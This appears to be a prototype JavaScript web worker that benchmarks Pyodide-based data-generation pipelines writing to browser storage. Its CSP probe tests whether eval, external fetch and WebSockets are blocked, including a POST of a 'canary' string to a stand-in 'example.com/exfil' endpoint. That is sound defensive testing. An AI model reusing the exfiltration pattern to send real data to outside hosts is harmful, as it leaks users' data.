// Spike worker: boots Pyodide and runs benchmark/py functions. Not production code.
let pyodide = null;
const VIOL = [];
self.addEventListener('securitypolicyviolation', e => VIOL.push({ directive: e.effectiveDirective, blocked: e.blockedURI, sample: (e.sample || '').slice(0, 60) }));
const reply = (id, ok, v) => self.postMessage(ok ? { id, ok, result: v } : { id, ok, error: String(v && v.stack || v) });

const ops = {
  async boot({ indexURL, packages = [], wheels = [], pyFiles = [] }) {
    const T = {}; let t = performance.now(); const lap = k => { T[k] = +(performance.now() - t).toFixed(1); t = performance.now(); };
    const mod = await import(indexURL + 'pyodide.mjs'); lap('import_pyodide_mjs_ms');
    pyodide = await mod.loadPyodide({ indexURL }); lap('loadPyodide_core_ms');
    for (const p of packages) { await pyodide.loadPackage(p); lap('pkg_' + p + '_ms'); }
    if (wheels.length) {
      await pyodide.loadPackage('micropip'); lap('pkg_micropip_ms');
      pyodide.globals.set('WHEELS', wheels);
      await pyodide.runPythonAsync('import micropip\nawait micropip.install(list(WHEELS), deps=False)'); lap('micropip_install_ms');
    }
    for (const f of pyFiles) { const src = await (await fetch(f)).text(); pyodide.FS.writeFile('/home/pyodide/' + f.split('/').pop(), src); }
    lap('pyfiles_ms');
    T.total_ms = +Object.values(T).reduce((a, b) => a + b, 0).toFixed(1);
    T.wasm_heap_bytes = pyodide._module.HEAPU8.length;
    T.js_heap_used = (performance.memory && performance.memory.usedJSHeapSize) || null;
    return T;
  },
  async py({ code, globals = {} }) {
    for (const [k, v] of Object.entries(globals)) pyodide.globals.set(k, v);
    const r = await pyodide.runPythonAsync(code);
    return r && r.toJs ? r.toJs({ dict_converter: Object.fromEntries }) : r;
  },
  async jsbench() { const m = await import('/jsbench.js'); return m.run(); },

  async features() {
    const f = { worker: true, opfsGetDirectory: !!(navigator.storage && navigator.storage.getDirectory), compressionStream: typeof CompressionStream !== 'undefined',
      webLocks: !!navigator.locks, deviceMemory: navigator.deviceMemory || null, hardwareConcurrency: navigator.hardwareConcurrency, performanceMemoryInWorker: !!performance.memory };
    try { const root = await navigator.storage.getDirectory(); const fh = await root.getFileHandle('feat.tmp', { create: true });
      const ah = await fh.createSyncAccessHandle(); ah.write(new Uint8Array([1, 2, 3])); ah.flush(); ah.close(); await root.removeEntry('feat.tmp'); f.syncAccessHandle = true; }
    catch (e) { f.syncAccessHandle = false; f.syncAccessError = String(e); }
    try { const est = await navigator.storage.estimate(); f.quotaMB = Math.round(est.quota / 2 ** 20); f.usageMB = Math.round(est.usage / 2 ** 20); } catch (e) { f.estimateError = String(e); }
    return f;
  },
  async pipeline({ rows, chunkRows, format = 'csv', seed = 7, runId, sink = 'opfs', stopAfterChunks = 0, holdLock = true }) {
    pyodide.runPython("import sys\nif '/home/pyodide' not in sys.path: sys.path.insert(0,'/home/pyodide')");
    const run = pyodide.pyimport('pipe').Run(seed, format);
    let release = null;
    if (holdLock && navigator.locks) await new Promise(res => navigator.locks.request('tdg-run-' + runId, () => new Promise(r => { release = r; res(); })));
    let handle = null, dir = null, offset = 0, genMs = 0, writeMs = 0, chunks = 0;
    const t0 = performance.now();
    try {
      if (sink === 'opfs') {
        const root = await navigator.storage.getDirectory(); dir = await root.getDirectoryHandle('tdg-staging', { create: true });
        const fh = await dir.getFileHandle(runId + '.part', { create: true }); handle = await fh.createSyncAccessHandle(); handle.truncate(0);
      }
      for (let start = 0; start < rows; start += chunkRows) {
        const n = Math.min(chunkRows, rows - start); const a = performance.now();
        const proxy = run.next(start, n, start === 0); const b = performance.now();
        const buf = proxy.getBuffer('u8');
        if (sink === 'opfs') { const w = handle.write(buf.data, { at: offset }); if (w !== buf.data.byteLength) throw new Error('short write ' + w); offset += w; }
        else if (sink === 'post') { const ab = buf.data.slice().buffer; self.postMessage({ chunk: ab }, [ab]); offset += ab.byteLength; }
        else offset += buf.data.byteLength;
        buf.release(); proxy.destroy(); genMs += b - a; writeMs += performance.now() - b; chunks++;
        if (stopAfterChunks && chunks >= stopAfterChunks) { self.postMessage({ stopped: runId }); await new Promise(r => setTimeout(r, 1e9)); }
      }
      if (handle) handle.flush();
    } catch (e) {
      if (handle) { try { handle.close(); } catch {} handle = null; try { await dir.removeEntry(runId + '.part'); } catch {} }
      if (release) release();
      return { ok: false, error: e.name + ': ' + e.message, bytesWrittenBeforeError: offset, chunks, partialRemoved: true };
    } finally { if (handle) handle.close(); }
    if (release) release();
    const total = performance.now() - t0;
    return { ok: true, rows: run.rows, bytes: run.bytes, bytesWritten: offset, crc32: run.crc, chunks, totalMs: Math.round(total), rowsPerSec: Math.round(rows / total * 1000),
      genSerializeMs: Math.round(genMs), sinkWriteMs: Math.round(writeMs), wasmHeapMB: Math.round(pyodide._module.HEAPU8.length / 2 ** 20) };
  },
  async cleanupOrphans() {
    const root = await navigator.storage.getDirectory(); const removed = [], kept = [];
    let dir; try { dir = await root.getDirectoryHandle('tdg-staging'); } catch { return { removed, kept }; }
    for await (const [name] of dir.entries()) {
      const runId = name.replace(/\.part$/, '');
      const free = await navigator.locks.request('tdg-run-' + runId, { ifAvailable: true }, lock => !!lock);
      if (free) { await dir.removeEntry(name); removed.push(name); } else kept.push(name);
    }
    return { removed, kept };
  },
  async listStaging() {
    const root = await navigator.storage.getDirectory(); const out = [];
    try { const dir = await root.getDirectoryHandle('tdg-staging'); for await (const [name, h] of dir.entries()) { const f = await h.getFile(); out.push({ name, size: f.size }); } } catch {}
    return out;
  },

  async parquetRun({ rows, chunkRows, runId, compression = 'snappy', seed = 7 }) {
    pyodide.runPython("import sys\nif '/home/pyodide' not in sys.path: sys.path.insert(0,'/home/pyodide')");
    const fm = pyodide.pyimport('fmts');
    const root = await navigator.storage.getDirectory(); const dir = await root.getDirectoryHandle('tdg-staging', { create: true });
    const fh = await dir.getFileHandle(runId + '.part', { create: true }); const handle = await fh.createSyncAccessHandle(); handle.truncate(0);
    let offset = 0; const cb = pyb => { const buf = pyb.getBuffer('u8'); const w = handle.write(buf.data, { at: offset }); if (w !== buf.data.byteLength) throw new Error('short write'); offset += w; buf.release(); };
    const t0 = performance.now(); let run;
    try {
      run = fm.ParquetRun(cb, seed, compression);
      for (let s = 0; s < rows; s += chunkRows) run.write_chunk(s, Math.min(chunkRows, rows - s));
      run.close(); handle.flush();
    } catch (e) { try { handle.close(); } catch {} return { ok: false, error: String(e).slice(0, 400) }; }
    handle.close();
    return { ok: true, rows, compression, bytes: run.bytes, crc32: run.crc, rowGroups: run.groups, totalMs: Math.round(performance.now() - t0), rowsPerSec: Math.round(rows / (performance.now() - t0) * 1000), wasmHeapMB: Math.round(pyodide._module.HEAPU8.length / 2 ** 20) };
  },

  async tryOpen({ name }) {
    const root = await navigator.storage.getDirectory(); const dir = await root.getDirectoryHandle('tdg-staging');
    try { const ah = await (await dir.getFileHandle(name)).createSyncAccessHandle(); ah.close(); return { opened: true }; } catch (e) { return { opened: false, error: e.name }; }
  },
  async estimate() { const e = await navigator.storage.estimate(); return { quotaMB: Math.round(e.quota / 2 ** 20), usageMB: Math.round(e.usage / 2 ** 20) }; },

  async violations() { return VIOL; },
  async cspProbe() {
    const r = {};
    try { r.eval = String(eval('1+1')); } catch (e) { r.eval = 'BLOCKED ' + e.name; }
    try { r.newFunction = String(new Function('return 2')()); } catch (e) { r.newFunction = 'BLOCKED ' + e.name; }
    try { await fetch('https://example.com/exfil', { method: 'POST', body: 'canary' }); r.fetchExternal = 'ALLOWED'; } catch (e) { r.fetchExternal = 'BLOCKED ' + e.name; }
    try { await fetch('/index.html'); r.fetchSelf = 'ALLOWED'; } catch (e) { r.fetchSelf = 'BLOCKED ' + e.name; }
    try { const sw = new WebSocket('wss://example.com/x'); await new Promise((res, rej) => { sw.onerror = () => rej(new Error('ws error')); sw.onopen = res; setTimeout(() => rej(new Error('timeout')), 1500); }); r.websocket = 'ALLOWED'; } catch (e) { r.websocket = 'BLOCKED/failed ' + e.message; }
    try { new Worker(URL.createObjectURL(new Blob(['1']))); r.blobWorker = 'ALLOWED'; } catch (e) { r.blobWorker = 'BLOCKED ' + e.name; }
    return r;
  },
  async info() { return { wasm_heap_bytes: pyodide._module.HEAPU8.length, js_heap_used: (performance.memory && performance.memory.usedJSHeapSize) || null }; },
};
self.onmessage = async e => {
  const { id, op, args } = e.data;
  try { reply(id, true, await ops[op](args || {})); } catch (err) { reply(id, false, err); }
};
